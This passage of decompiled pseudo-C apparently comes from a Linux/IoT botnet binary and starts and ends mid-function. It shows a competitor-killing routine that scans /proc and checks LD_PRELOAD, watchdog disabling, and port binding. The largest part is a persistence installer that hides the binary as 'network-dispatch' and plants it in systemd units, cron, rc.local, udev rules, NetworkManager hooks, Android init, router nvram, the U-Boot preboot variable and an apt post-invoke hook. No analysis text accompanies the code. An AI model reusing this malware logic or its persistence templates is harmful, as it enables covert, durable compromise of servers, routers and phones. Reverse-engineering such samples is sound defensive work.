  *(undefined8 *)(puVar11 + 0x3ff0) = *(undefined8 *)(in_FS_OFFSET + 0x28);
  if (DAT_0055b880 == 0) {
    *(undefined8 *)(puVar11 + -0x1060) = 0x414c3d;
    FUN_00414b9a();
  }
  *(undefined8 *)(puVar11 + -0x1060) = 0x414c49;
  lVar8 = FUN_00456a30("/proc");
  *(long *)(puVar11 + -0x1050) = lVar8;
  if (lVar8 == 0) {
    if (*(long *)(puVar11 + 0x3ff0) == *(long *)(in_FS_OFFSET + 0x28)) {
      return;
    }
  }
  else {
LAB_00414c57:
    *(undefined8 *)(puVar11 + -0x1060) = 0x414c61;
    lVar8 = FUN_00456c30(*(undefined8 *)(puVar11 + -0x1050));
    if (lVar8 != 0) {
      if ((byte)(*(char *)(lVar8 + 0x13) - 0x31U) < 9) {
        lVar8 = lVar8 + 0x13;
        *(undefined8 *)(puVar11 + -0x1060) = 0x414c81;
        iVar4 = FUN_004205e0(lVar8);
        if (iVar4 != 1) {
          *(undefined8 *)(puVar11 + -0x1060) = 0x414c8e;
          iVar5 = FUN_00457fa0();
          if (iVar5 != iVar4) {
            *(undefined8 *)(puVar11 + -0x1060) = 0x414c98;
            iVar5 = FUN_00457fb0();
            if (iVar5 != iVar4) {
              pcVar1 = puVar11 + 0x1ff0;
              *(undefined8 *)(puVar11 + -0x1060) = 0x414cb4;
              iVar5 = FUN_004041e1(pcVar1,"/proc/");
              *(undefined8 *)(puVar11 + -0x1060) = 0x414cc5;
              iVar6 = FUN_004041e1(pcVar1 + iVar5,lVar8);
              *(undefined8 *)(puVar11 + -0x1060) = 0x414cd7;
              FUN_004041e1(pcVar1 + iVar5 + iVar6,"/comm");
              *(undefined8 *)(puVar11 + -0x1060) = 0x414ce3;
              iVar5 = FUN_00459f30(pcVar1,0);
              if (-1 < iVar5) {
                *(undefined8 *)(puVar11 + -0x1060) = 0x414cfb;
                iVar6 = FUN_00459ff0(iVar5,puVar11 + -0x1030,0x1f);
                *(undefined8 *)(puVar11 + -0x1060) = 0x414d08;
                FUN_00459d80(iVar5);
                if (iVar6 < 1) {
                  puVar11[-0x1030] = 0;
                }
                else {
                  if (puVar11[(long)iVar6 + -0x1031] == '\n') {
                    iVar6 = iVar6 + -1;
                  }
                  puVar11[(long)iVar6 + -0x1030] = 0;
                }
              }
              plVar10 = &DAT_0055d320;
              if (puVar11[-0x1030] == '\0') {
LAB_00414d57:
                *(undefined8 *)(puVar11 + -0x1060) = 0x414d68;
                iVar5 = FUN_004041e1(puVar11 + -0x1010,"/proc/");
                *(undefined8 *)(puVar11 + -0x1060) = 0x414d7b;
                iVar6 = FUN_004041e1(puVar11 + (long)iVar5 + -0x1010,lVar8);
                puVar2 = puVar11 + -0x10;
                *(undefined8 *)(puVar11 + -0x1060) = 0x414d95;
                FUN_004041e1(puVar11 + (long)iVar5 + -0x1010 + iVar6,"/exe");
                *(undefined8 *)(puVar11 + -0x1060) = 0x414da7;
                iVar5 = FUN_0045a010(puVar11 + -0x1010,puVar2,0xfff);
                if (iVar5 < 1) goto LAB_00414c57;
                *(undefined8 *)(puVar11 + 0x1ff0) = 0x6574656c65642820;
                puVar11[(long)iVar5 + -0x10] = 0;
                *(undefined4 *)(puVar11 + 0x1ff7) = 0x296465;
                if (iVar5 < 0xb) {
LAB_00414de2:
                  *(undefined4 *)(puVar11 + -0x1058) = 0;
                }
                else {
                  *(undefined1 **)(puVar11 + -0x1058) = puVar11 + (long)iVar5 + -0x1a;
                  *(undefined8 *)(puVar11 + -0x1060) = 0x414dfd;
                  iVar6 = FUN_00404125(puVar11 + (long)iVar5 + -0x1a,pcVar1);
                  if (iVar6 == 0) goto LAB_00414de2;
                  **(undefined1 **)(puVar11 + -0x1058) = 0;
                  iVar5 = iVar5 + -10;
                  *(undefined4 *)(puVar11 + -0x1058) = 1;
                }
                *(undefined8 *)(puVar11 + -0x1060) = 0x414e25;
                iVar6 = FUN_004043e7(puVar2,iVar5,".wj0s_update");
                if (iVar6 != -1) goto LAB_00414c57;
                if (0 < DAT_0055b884) {
                  *(undefined8 *)(puVar11 + -0x1060) = 0x414e5a;
                  iVar6 = FUN_00404125(puVar2,&DAT_0055b8a0);
                  if (iVar6 != 0) goto LAB_00414c57;
                }
                *(undefined8 *)(puVar11 + -0x1060) = 0x414e41;
                iVar6 = FUN_0040ff64(puVar2,iVar5);
                if (iVar6 != 0) goto LAB_00414c57;
                *(undefined8 *)(puVar11 + -0x1060) = 0x414e6e;
                iVar6 = FUN_0041000c(puVar2,iVar5);
                if (iVar6 == 0) {
                  puVar3 = puVar11 + 0xff0;
                  *(undefined4 *)(puVar11 + -0x103c) = 0;
                  *(undefined8 *)(puVar11 + -0x1060) = 0x414e91;
                  iVar6 = FUN_004041e1(puVar3,"/proc/");
                  *(undefined1 **)(puVar11 + -0x1048) = puVar3 + iVar6;
                  *(undefined8 *)(puVar11 + -0x1060) = 0x414ea4;
                  iVar6 = FUN_004041e1(puVar3 + iVar6,lVar8);
                  *(undefined8 *)(puVar11 + -0x1060) = 0x414eba;
                  FUN_004041e1(*(long *)(puVar11 + -0x1048) + (long)iVar6,"/cmdline");
                  *(undefined8 *)(puVar11 + -0x1060) = 0x414eca;
                  iVar7 = FUN_004105d6(puVar3,pcVar1,0x2000);
                  pcVar9 = pcVar1;
                  for (iVar6 = *(int *)(puVar11 + -0x103c); iVar6 < iVar7; iVar6 = iVar6 + 1) {
                    if (*pcVar9 == '\0') {
                      *pcVar9 = ' ';
                    }
                    pcVar9 = pcVar9 + 1;
                  }
                  if (0 < iVar7) {
                    *(undefined8 *)(puVar11 + -0x1060) = 0x414ef2;
                    iVar6 = FUN_0041000c(pcVar1);
                    if (iVar6 != 0) goto LAB_0041504a;
                  }
                  *(undefined8 *)(puVar11 + -0x1060) = 0x414f09;
                  iVar6 = FUN_004041e1(puVar3,"/proc/");
                  *(undefined1 **)(puVar11 + -0x1048) = puVar3 + iVar6;
                  *(undefined8 *)(puVar11 + -0x1060) = 0x414f1c;
                  iVar6 = FUN_004041e1(puVar3 + iVar6,lVar8);
                  *(undefined8 *)(puVar11 + -0x1060) = 0x414f32;
                  FUN_004041e1(*(long *)(puVar11 + -0x1048) + (long)iVar6,"/maps");
                  *(undefined8 *)(puVar11 + -0x1060) = 0x414f42;
                  iVar6 = FUN_004105d6(puVar3,pcVar1,0x2000);
                  if (0 < iVar6) {
                    *(undefined8 *)(puVar11 + -0x1060) = 0x414f5c;
                    iVar6 = FUN_0041000c(pcVar1,iVar6);
                    if (iVar6 != 0) goto LAB_0041504a;
                  }
                  if (*(int *)(puVar11 + -0x1058) == 0) {
                    *(undefined8 *)(puVar11 + -0x1060) = 0x414f70;
                    iVar6 = FUN_004100f9(puVar2,iVar5);
                    if (iVar6 == 0) {
                      *(undefined8 *)(puVar11 + -0x1060) = 0x414f83;
                      iVar6 = FUN_00410046(puVar2,iVar5);
                      if (iVar6 == 0) {
                        *(undefined4 *)(puVar11 + -0x103c) = 0;
                        *(undefined8 *)(puVar11 + -0x1060) = 0x414f9e;
                        iVar6 = FUN_004041e1(puVar3,"/proc/");
                        *(undefined1 **)(puVar11 + -0x1048) = puVar3 + iVar6;
                        *(undefined8 *)(puVar11 + -0x1060) = 0x414fb1;
                        iVar6 = FUN_004041e1(puVar3 + iVar6,lVar8);
                        *(undefined8 *)(puVar11 + -0x1060) = 0x414fc7;
                        FUN_004041e1(*(long *)(puVar11 + -0x1048) + (long)iVar6,"/environ");
                        *(undefined8 *)(puVar11 + -0x1060) = 0x414fd3;
                        iVar6 = FUN_00459f30(puVar3,0);
                        if (-1 < iVar6) {
                          *(undefined8 *)(puVar11 + -0x1060) = 0x414fed;
                          iVar7 = FUN_00459ff0(iVar6,pcVar1,0xfff);
                          *(undefined8 *)(puVar11 + -0x1060) = 0x414ff8;
                          FUN_00459d80(iVar6);
                          if (0 < iVar7) {
                            iVar6 = *(int *)(puVar11 + -0x103c);
                            do {
                              for (lVar8 = (long)iVar6;
                                  (iVar12 = (int)lVar8, iVar12 < iVar7 &&
                                  (puVar11[lVar8 + 0x1ff0] != '\0')); lVar8 = lVar8 + 1) {
                              }
                              if (0xb < iVar12 - iVar6) {
                                *(undefined8 *)(puVar11 + -0x1060) = 0x415046;
                                iVar6 = FUN_004043e7(pcVar1 + iVar6,iVar12 - iVar6,"LD_PRELOAD=");
                                if (iVar6 != -1) goto LAB_0041504a;
                              }
                              iVar6 = iVar12 + 1;
                            } while (iVar6 < iVar7);
                          }
                        }
                        goto LAB_00414c57;
                      }
                    }
                  }
                }
LAB_0041504a:
                *(undefined8 *)(puVar11 + -0x1060) = 0x415055;
                iVar6 = FUN_004148aa(puVar2,iVar5);
                if (iVar6 != 0) goto LAB_00414c57;
                *(undefined8 *)(puVar11 + -0x1060) = 0x41506c;
                iVar6 = FUN_0045b180(0x1b2,iVar4,0);
                if (*(int *)(puVar11 + -0x1058) == 0) {
                  *(undefined8 *)(puVar11 + -0x1060) = 0x415083;
                  iVar5 = FUN_004100f9(puVar2,iVar5);
                  if (iVar5 == 0) {
                    *(undefined8 *)(puVar11 + -0x1060) = 0x41508f;
                    FUN_0045a110(puVar2);
                  }
                }
                *(undefined8 *)(puVar11 + -0x1060) = 0x41509a;
                FUN_00413f26(iVar6,iVar4);
              }
              else {
                do {
                  if (*plVar10 == 0) goto LAB_00414d57;
                  plVar10 = plVar10 + 1;
                  *(undefined8 *)(puVar11 + -0x1060) = 0x414d4e;
                  iVar5 = FUN_00404125(puVar11 + -0x1030);
                } while (iVar5 == 0);
                *(undefined8 *)(puVar11 + -0x1060) = 0x4150ee;
                iVar6 = FUN_0045b180(0x1b2,iVar4,0);
                *(undefined8 *)(puVar11 + -0x1060) = 0x4150fb;
                FUN_00413f26(iVar6,iVar4);
              }
              if (-1 < iVar6) {
                *(undefined8 *)(puVar11 + -0x1060) = 0x4150aa;
                FUN_00459d80(iVar6);
              }
            }
          }
        }
      }
      goto LAB_00414c57;
    }
    if (*(long *)(puVar11 + 0x3ff0) == *(long *)(in_FS_OFFSET + 0x28)) {
      FUN_004568d0(*(undefined8 *)(puVar11 + -0x1050));
      return;
    }
  }
  *(undefined8 *)(puVar11 + -0x1060) = 0x41511f;
  FUN_0045c240();
}

// ---- FUN_0041536c @ 0041536c ----

void FUN_0041536c(void)

{
  uint uVar1;
  undefined2 uVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  long lVar6;
  uint *puVar7;
  undefined4 *puVar8;
  long lVar9;
  long in_FS_OFFSET;
  byte bVar10;
  undefined4 local_84;
  undefined4 local_80;
  undefined8 local_7c;
  undefined4 local_74;
  undefined8 local_70;
  undefined4 uStack_68;
  undefined4 uStack_64;
  char *local_60;
  uint local_50 [7];
  uint local_34;
  long local_30;
  
  bVar10 = 0;
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  DAT_0054f4bc = FUN_00457970();
  if ((DAT_0054f4bc < 1) && (DAT_0054f4bc != -1)) {
    lVar9 = 0;
    FUN_004588a0(5);
    FUN_00414b9a();
    local_74 = 0xce85915f;
    local_7c = 0x1d7b15b309130017;
    do {
      uVar2 = *(undefined2 *)((long)&local_7c + lVar9 * 2);
      local_80 = 1;
      uVar2 = CONCAT11((char)uVar2,(char)((ushort)uVar2 >> 8));
      FUN_0041492d();
      uStack_64 = 0;
      local_70._4_4_ = 0;
      uStack_68 = 0;
      local_70._0_2_ = 2;
      local_70._2_2_ = uVar2;
      iVar3 = FUN_0045bf00(2,1,0);
      if (iVar3 != -1) {
        FUN_0045bec0(iVar3,1,2,&local_80,4);
        iVar4 = FUN_0045bd40(iVar3,&local_70,0x10);
        if (iVar4 < 0) {
          FUN_00459d80(iVar3);
        }
        else {
          FUN_0045be10(iVar3,1);
        }
      }
      local_84 = 1;
      local_80 = 0;
      iVar3 = FUN_0045bf00(10,1,0);
      if (iVar3 != -1) {
        FUN_0045bec0(iVar3,1,2,&local_84,4);
        FUN_0045bec0(iVar3,0x29,0x1a,&local_80,4);
        puVar8 = (undefined4 *)((long)&local_70 + 4);
        for (lVar6 = 6; lVar6 != 0; lVar6 = lVar6 + -1) {
          *puVar8 = 0;
          puVar8 = puVar8 + (ulong)bVar10 * -2 + 1;
        }
        local_70._0_2_ = 10;
        local_70._2_2_ = uVar2;
        iVar4 = FUN_0045bd40(iVar3,&local_70,0x1c);
        if (iVar4 < 0) {
          FUN_00459d80(iVar3);
        }
        else {
          FUN_0045be10(iVar3);
        }
      }
      lVar9 = lVar9 + 1;
    } while (lVar9 != 6);
    local_80 = 1;
    lVar9 = 0;
    local_70._0_2_ = 0x422c;
    local_70._2_2_ = 0x51;
    local_70._4_4_ = 0;
    uStack_68 = 0x51423a;
    uStack_64 = 0;
    local_60 = "/dev/misc/watchdog";
    do {
      iVar3 = FUN_00459f30((&local_70)[lVar9],2);
      if (-1 < iVar3) {
        FUN_0045ad90(iVar3,0x80045704,&local_80);
        FUN_0045a1c0(iVar3,&DAT_0051425c,1);
        lVar6 = (long)DAT_0055b868;
        if (DAT_0055b868 < 4) {
          DAT_0055b868 = DAT_0055b868 + 1;
          (&DAT_0055b870)[lVar6] = iVar3;
        }
      }
      lVar9 = lVar9 + 1;
    } while (lVar9 != 3);
    do {
      FUN_00414bf1();
      iVar3 = FUN_00459f30("/dev/shm/.nswarm",0);
      if (-1 < iVar3) {
        puVar7 = local_50;
        lVar9 = FUN_00459ff0(iVar3,puVar7,0x20);
        FUN_00459d80(iVar3);
        if (7 < lVar9) {
          do {
            uVar1 = *puVar7;
            if (((1 < uVar1) && (uVar5 = FUN_00457fa0(), uVar1 != uVar5)) &&
               (iVar3 = FUN_0045b180(0x1b2,*puVar7,0), -1 < iVar3)) {
              FUN_00413f26(iVar3);
              FUN_00459d80(iVar3);
            }
            puVar7 = puVar7 + 1;
          } while (puVar7 != &local_34);
          FUN_0045a110("/dev/shm/.nswarm");
        }
      }
      FUN_00410ade();
      local_80 = 0;
      for (lVar9 = 0; (int)lVar9 < DAT_0055b868; lVar9 = lVar9 + 1) {
        if (-1 < (int)(&DAT_0055b870)[lVar9]) {
          FUN_0045ad90((&DAT_0055b870)[lVar9],0x80045705,&local_80);
        }
      }
      FUN_004588a0(5);
    } while( true );
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_0045c240();
}

// ---- FUN_00415901 @ 00415901 ----

void FUN_00415901(void)

{
  undefined *puVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  long lVar5;
  undefined8 uVar6;
  undefined8 uVar7;
  undefined **extraout_RDX;
  undefined **extraout_RDX_00;
  undefined *extraout_RDX_01;
  undefined *extraout_RDX_02;
  undefined *puVar8;
  long *plVar9;
  long *plVar10;
  undefined1 *puVar11;
  char *pcVar12;
  char *pcVar13;
  undefined8 in_R10;
  undefined **ppuVar14;
  undefined **ppuVar15;
  long in_FS_OFFSET;
  undefined1 uVar16;
  char cVar17;
  char cVar18;
  uint local_307c;
  undefined8 local_3078;
  undefined8 local_3070;
  undefined8 local_3068;
  undefined8 local_3060;
  undefined1 local_3058 [24];
  uint local_3040;
  undefined8 local_3010;
  undefined8 local_3000;
  undefined1 local_2fc4 [400];
  undefined1 local_2e34 [500];
  undefined1 local_2c40 [1024];
  undefined1 local_2840 [2048];
  undefined1 local_2040 [8192];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  lVar5 = FUN_0045a010("/proc/self/exe",&DAT_00558740,0xfff);
  if (0 < lVar5) {
    (&DAT_00558740)[lVar5] = 0;
    iVar2 = FUN_00459f30(&DAT_00558740,0);
    if (-1 < iVar2) {
      for (plVar9 = &DAT_0055cf00; *plVar9 != 0; plVar9 = plVar9 + 1) {
        FUN_00412793();
        FUN_0041099d(*plVar9);
        FUN_00459ed0(iVar2,0,0);
        iVar3 = FUN_00459f30(*plVar9,0x241,0x1ed);
        if (-1 < iVar3) {
          while( true ) {
            lVar5 = FUN_00459ff0(iVar2,local_2040,0x2000);
            if (lVar5 < 1) break;
            FUN_0045a1c0(iVar3,local_2040,lVar5);
          }
          FUN_00459d80(iVar3);
          FUN_00410a17(*plVar9);
        }
      }
      FUN_00459d80(iVar2);
    }
    iVar2 = FUN_00459cf0("/usr/local/bin/network-dispatch",0);
    plVar9 = &DAT_0055cf00;
    if (iVar2 == 0) {
LAB_00415a2a:
      pcVar12 = "/usr/local/bin/network-dispatch";
    }
    else {
      do {
        plVar10 = plVar9;
        if (*plVar10 == 0) goto LAB_00415a2a;
        iVar2 = FUN_00459cf0(*plVar10,0);
        plVar9 = plVar10 + 1;
      } while (iVar2 != 0);
      pcVar12 = (char *)*plVar10;
    }
    puVar11 = local_2040;
    iVar2 = FUN_00459cf0("/run/systemd/system",0);
    if (iVar2 == 0) {
      FUN_0045c180(local_2840,0x400,2,0x400,
                   "[Unit]\nDescription=Network Dispatch\nAfter=network.target\n\n[Service]\nType=simple\nExecStart=%s\nRestart=always\nRestartSec=10\nStandardOutput=null\nStandardError=null\n\n[Install]\nWantedBy=multi-user.target\n"
                   ,pcVar12);
      FUN_00412816("/etc/systemd/system/network-dispatch.service",local_2840);
      FUN_00411eb4("systemctl","daemon-reload",0);
      FUN_00411eb4("systemctl","enable","network-dispatch.service");
      FUN_00411eb4("systemctl","start","network-dispatch.service");
      FUN_00410a17("/etc/systemd/system/network-dispatch.service");
      FUN_00412816("/etc/systemd/system/network-dispatch.timer",
                   "[Unit]\nDescription=ND Timer\n\n[Timer]\nOnBootSec=30s\nOnUnitActiveSec=1min\nUnit=network-dispatch.service\n\n[Install]\nWantedBy=timers.target\n"
                  );
      FUN_00411eb4("systemctl","enable","network-dispatch.timer");
      FUN_00410a17("/etc/systemd/system/network-dispatch.timer");
      FUN_0045c180(puVar11,0x400,2,0x400,
                   "[Unit]\nDescription=ND Path\n\n[Path]\nPathChanged=%s\nPathExists=%s\nUnit=network-dispatch.service\n\n[Install]\nWantedBy=multi-user.target\n"
                   ,pcVar12,pcVar12,in_R10);
      FUN_00412816("/etc/systemd/system/network-dispatch.path",puVar11);
      FUN_00411eb4("systemctl","enable","network-dispatch.path");
      FUN_00410a17("/etc/systemd/system/network-dispatch.path");
      FUN_004120a6("/etc/systemd/network");
      FUN_0045c180(local_2c40,600,2,600,"[Match]\nName=*\n\n[Link]\nActivatedBy=%s\n",pcVar12);
      FUN_00412816("/etc/systemd/network/99-default.link",local_2c40);
    }
    FUN_0045c180(puVar11,0x400,2,0x400,
                 "#!/bin/sh\nd=\"$1\"\n[ -z \"$d\" ] && exit 0\ncat > \"$d/network-dispatch.service\" <<EOF\n[Unit]\nDescription=ND\n[Service]\nType=simple\nExecStart=%s\nRestart=always\nEOF\nmkdir -p \"$d/multi-user.target.wants\"\nln -sf \"$d/network-dispatch.service\" \"$d/multi-user.target.wants/nd.service\"\nexit 0\n"
                 ,pcVar12);
    ppuVar14 = &PTR_s__etc_cron_hourly_network_dispatc_0054a8c0;
    FUN_004120a6("/etc/systemd/system-generators");
    FUN_00412816("/etc/systemd/system-generators/network-dispatch-gen",puVar11);
    FUN_00459d50("/etc/systemd/system-generators/network-dispatch-gen",0x1ed);
    FUN_00410a17("/etc/systemd/system-generators/network-dispatch-gen");
    FUN_0045c180(puVar11,0x1040,2,0x1040,"@reboot root %s &\n",&DAT_00558740);
    FUN_004120a6("/etc/cron.d");
    FUN_00412816("/etc/cron.d/network-dispatch",puVar11);
    FUN_00459d50("/etc/cron.d/network-dispatch",0x180);
    pcVar13 = "/etc/cron.d/network-dispatch";
    FUN_00410a17();
    FUN_0045c180(local_2c40,0x400,2,0x400,
                 "#!/bin/sh\n[ -x %s ] || exit 0\npgrep -f network-dispatch >/dev/null 2>&1 || %s &\n"
                 ,pcVar12,pcVar12,pcVar13);
    FUN_004120a6("/etc/update-motd.d");
    while( true ) {
      puVar8 = *ppuVar14;
      ppuVar14 = ppuVar14 + 1;
      if (puVar8 == (undefined *)0x0) break;
      FUN_00412816(puVar8,local_2c40);
      FUN_00459d50(puVar8,0x1ed);
      FUN_00410a17(puVar8);
    }
    FUN_004120a6("/var/spool/cron");
    ppuVar14 = &PTR_s__var_spool_cron_crontabs_root_0054a880;
    FUN_004120a6("/var/spool/cron/crontabs");
    FUN_0045c180(local_2840,0x800,2,0x800,"* * * * * [ -x %s ] || %s\n@reboot %s &\n",pcVar12,
                 pcVar12,pcVar12);
    while( true ) {
      puVar8 = *ppuVar14;
      ppuVar14 = ppuVar14 + 1;
      if (puVar8 == (undefined *)0x0) break;
      FUN_00412816(puVar8,local_2840);
      FUN_00459d50(puVar8,0x180);
      FUN_00410a17(puVar8);
    }
    iVar2 = FUN_004104c9("/etc/rc.local",pcVar12);
    if (iVar2 == 0) {
      FUN_0045c180(puVar11,0x1040,2,0x1040,"\n%s &\n",&DAT_00558740);
      FUN_0041099d("/etc/rc.local");
      iVar2 = FUN_00459f30("/etc/rc.local",0x441,0x1ed);
      if (-1 < iVar2) {
        uVar6 = thunk_FUN_0043ec50(puVar11);
        FUN_0045a1c0(iVar2,puVar11,uVar6);
        FUN_00459d80(iVar2);
      }
      FUN_00410a17("/etc/rc.local");
    }
    FUN_0045c180(puVar11,0x200,2,0x200,"\n[ -x %s ] && (%s &) >/dev/null 2>&1\n",pcVar12,pcVar12);
    FUN_004120a6("/etc/profile.d");
    FUN_004120a6("/root/.config/fish/conf.d");
    FUN_004120a6("/root/.config/elvish");
    FUN_004120a6("/etc/fish/conf.d");
    FUN_004120a6(&DAT_00514850);
    for (ppuVar15 = &PTR_s__etc_profile_d_00_net_sh_0054a780; puVar8 = *ppuVar15,
        puVar8 != (undefined *)0x0; ppuVar15 = ppuVar15 + 1) {
      iVar2 = FUN_004104c9(puVar8,pcVar12,ppuVar14);
      ppuVar14 = extraout_RDX;
      if (iVar2 == 0) {
        FUN_00412816(puVar8,puVar11);
        FUN_00459d50(puVar8,0x1a4);
        FUN_00410a17(puVar8);
        ppuVar14 = extraout_RDX_00;
      }
    }
    ppuVar14 = &PTR_s__etc_rcS_d_S99network_dispatch_0054a720;
    FUN_0045c180(puVar11,0x578,2,0x578,
                 "#!/bin/sh /etc/rc.common\nSTART=99\nSTOP=01\nUSE_PROCD=1\nstart_service() {\n procd_open_instance\n procd_set_param command %s\n procd_set_param respawn 3600 5 0\n procd_close_instance\n}\ncase \"$1\" in start|\"\") [ -x %s ] && %s & ;; stop) ;; esac\nexit 0\n"
                 ,pcVar12,pcVar12,pcVar12);
    FUN_00412816("/etc/init.d/network-dispatch",puVar11);
    FUN_00459d50("/etc/init.d/network-dispatch",0x1ed);
    FUN_00410a17("/etc/init.d/network-dispatch");
    while( true ) {
      puVar8 = *ppuVar14;
      ppuVar14 = ppuVar14 + 1;
      if (puVar8 == (undefined *)0x0) break;
      FUN_0045a110(puVar8);
      FUN_0045a0d0("/etc/init.d/network-dispatch",puVar8);
    }
    FUN_00411eb4("/etc/init.d/network-dispatch","enable",0);
    iVar2 = FUN_004104c9("/etc/inittab",pcVar12);
    if (iVar2 == 0) {
      FUN_0045c180(puVar11,0x200,2,0x200,"\n::respawn:%s\n",pcVar12);
      FUN_0041099d("/etc/inittab");
      iVar2 = FUN_00459f30("/etc/inittab",0x441,0x1a4);
      if (-1 < iVar2) {
        uVar6 = thunk_FUN_0043ec50(puVar11);
        FUN_0045a1c0(iVar2,puVar11,uVar6);
        FUN_00459d80(iVar2);
      }
      FUN_00410a17("/etc/inittab");
    }
    pcVar13 = 
    "ACTION==\"add\", SUBSYSTEM==\"net\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"usb\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"block\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"input\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"power_supply\", RUN+=\"%s\"\n"
    ;
    lVar5 = 0;
    FUN_0045c180(puVar11,800,2,800,
                 "ACTION==\"add\", SUBSYSTEM==\"net\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"usb\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"block\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"input\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"power_supply\", RUN+=\"%s\"\n"
                 ,pcVar12,pcVar12,pcVar12,pcVar12,pcVar12);
    FUN_004120a6("/etc/udev/rules.d");
    FUN_00412816("/etc/udev/rules.d/99-network-dispatch.rules",puVar11);
    FUN_00410a17("/etc/udev/rules.d/99-network-dispatch.rules");
    uVar6 = 600;
    FUN_0045c180(puVar11,600,2,600,
                 "#!/bin/sh\n[ -x %s ] || exit 0\npgrep -f network-dispatch >/dev/null 2>&1 || (%s &)\n"
                 ,pcVar12,pcVar12,pcVar13);
    do {
      ppuVar14 = &PTR_s__etc_NetworkManager_dispatcher_d_0054a680 + lVar5;
      lVar5 = lVar5 + 1;
      FUN_004120a6(*ppuVar14);
    } while (lVar5 != 7);
    ppuVar14 = &PTR_s__etc_NetworkManager_dispatcher_d_0054a680;
    while( true ) {
      puVar8 = *ppuVar14;
      ppuVar14 = ppuVar14 + 1;
      if (puVar8 == (undefined *)0x0) break;
      FUN_00412816(puVar8,puVar11);
      FUN_00459d50(puVar8,0x1ed);
      FUN_00410a17(puVar8);
    }
    ppuVar14 = &PTR_s__etc_sv_network_dispatch_0054a640;
    FUN_0045c180(local_2840,600,2,600,"#!/bin/sh\n[ -x %s ] && (%s &)\n",pcVar12,pcVar12,uVar6);
    FUN_004120a6("/etc/local.d");
    FUN_00412816("/etc/local.d/network-dispatch.start",local_2840);
    FUN_00459d50("/etc/local.d/network-dispatch.start",0x1ed);
    FUN_00410a17("/etc/local.d/network-dispatch.start");
    while( true ) {
      puVar8 = *ppuVar14;
      ppuVar14 = ppuVar14 + 1;
      if (puVar8 == (undefined *)0x0) break;
      FUN_004120a6(puVar8);
      FUN_0045c180(puVar11,600,2,600,"%s/run",puVar8);
      FUN_0045c180(local_2c40,300,2,300,"#!/bin/sh\nexec %s\n",pcVar12);
      FUN_00412816(puVar11,local_2c40);
      FUN_00459d50(puVar11,0x1ed);
      FUN_00410a17(puVar11);
      FUN_0045a110("/var/service/network-dispatch");
      FUN_0045a0d0(puVar8,"/var/service/network-dispatch");
    }
    ppuVar14 = &PTR_s__system_etc_init_d_0054a600;
    FUN_004120a6("/etc/s6/services/network-dispatch");
    FUN_00412816("/etc/s6/services/network-dispatch/run","#!/bin/execlineb -P\n");
    FUN_00410a17("/etc/s6/services/network-dispatch/run");
    FUN_004120a6("/etc/dinit.d");
    FUN_00412816("/etc/dinit.d/network-dispatch",
                 "type = process\nrestart = true\nsmooth-recovery = true\n");
    FUN_00410a17("/etc/dinit.d/network-dispatch");
    pcVar13 = "#!/system/bin/sh\n[ -x %s ] && (%s &)\n";
    FUN_0045c180(local_2840,400,2,400,"#!/system/bin/sh\n[ -x %s ] && (%s &)\n",pcVar12,pcVar12);
    while( true ) {
      puVar1 = *ppuVar14;
      if (puVar1 == (undefined *)0x0) break;
      iVar2 = FUN_0045a040(puVar1,local_3058,puVar8);
      puVar8 = extraout_RDX_01;
      if ((iVar2 == 0) && ((local_3040 & 0xf000) == 0x4000)) {
        pcVar13 = "%s/99-network-dispatch";
        FUN_0045c180(puVar11,600,2,600,"%s/99-network-dispatch",puVar1);
        FUN_00412816(puVar11,local_2840);
        FUN_00459d50(puVar11,0x1ed);
        FUN_00410a17(puVar11);
        puVar8 = extraout_RDX_02;
      }
      ppuVar14 = ppuVar14 + 1;
    }
    iVar2 = FUN_0045a040("/system/etc/init",local_3058,puVar8);
    if ((iVar2 == 0) && ((local_3040 & 0xf000) == 0x4000)) {
      pcVar13 = 
      "service netdispatch %s\n    class main\n    user root\n    oneshot\n    disabled\n\non property:sys.boot_completed=1\n    start netdispatch\n\non property:dev.bootcomplete=1\n    start netdispatch\n"
      ;
      FUN_0045c180(puVar11,700,2,700,
                   "service netdispatch %s\n    class main\n    user root\n    oneshot\n    disabled\n\non property:sys.boot_completed=1\n    start netdispatch\n\non property:dev.bootcomplete=1\n    start netdispatch\n"
                   ,pcVar12);
      FUN_00412816("/system/etc/init/netdispatch.rc",puVar11);
      FUN_00459d50("/system/etc/init/netdispatch.rc",0x1a4);
      FUN_00410a17("/system/etc/init/netdispatch.rc");
    }
    FUN_00411eb4("nvram","set","rc_startup=/etc/init.d/network-dispatch start");
    FUN_00411eb4("nvram","set","sys_startup=/etc/init.d/network-dispatch start");
    FUN_00411eb4("nvram","set","misc_http_x=1");
    FUN_00411eb4("nvram","commit",0);
    iVar2 = FUN_00457970();
    cVar18 = '\0';
    cVar17 = iVar2 < 0;
    uVar16 = iVar2 == 0;
    if ((bool)uVar16) {
      uVar4 = FUN_00459f30("/dev/null",1);
      puVar11 = (undefined1 *)(ulong)uVar4;
      if (-1 < (int)uVar4) {
        FUN_00459db0(uVar4,1);
        FUN_00459db0(uVar4,2);
        FUN_00459d80(uVar4);
      }
      cVar18 = '\0';
      cVar17 = '\0';
      uVar16 = 1;
      FUN_00456f80("fw_printenv","fw_printenv","bootcmd",0);
      iVar2 = FUN_00456d50(0x7f);
    }
    if (!(bool)uVar16 && cVar18 == cVar17) {
      local_307c = 0;
      FUN_00459ce0(iVar2,&local_307c,0);
      if ((local_307c & 0xff7f) == 0) {
        pcVar13 = "sh %s &";
        FUN_0045c180(puVar11,0x4b0,2,0x4b0,"sh %s &",pcVar12);
        FUN_00411eb4("fw_setenv","preboot",puVar11);
      }
    }
    FUN_004120a6("/etc/apt/apt.conf.d");
    FUN_0045c180(local_2c40,800,2,800,"DPkg::Post-Invoke {\"[ -x %s ] || %s || true\";};\n",pcVar12,
                 pcVar12,pcVar13);
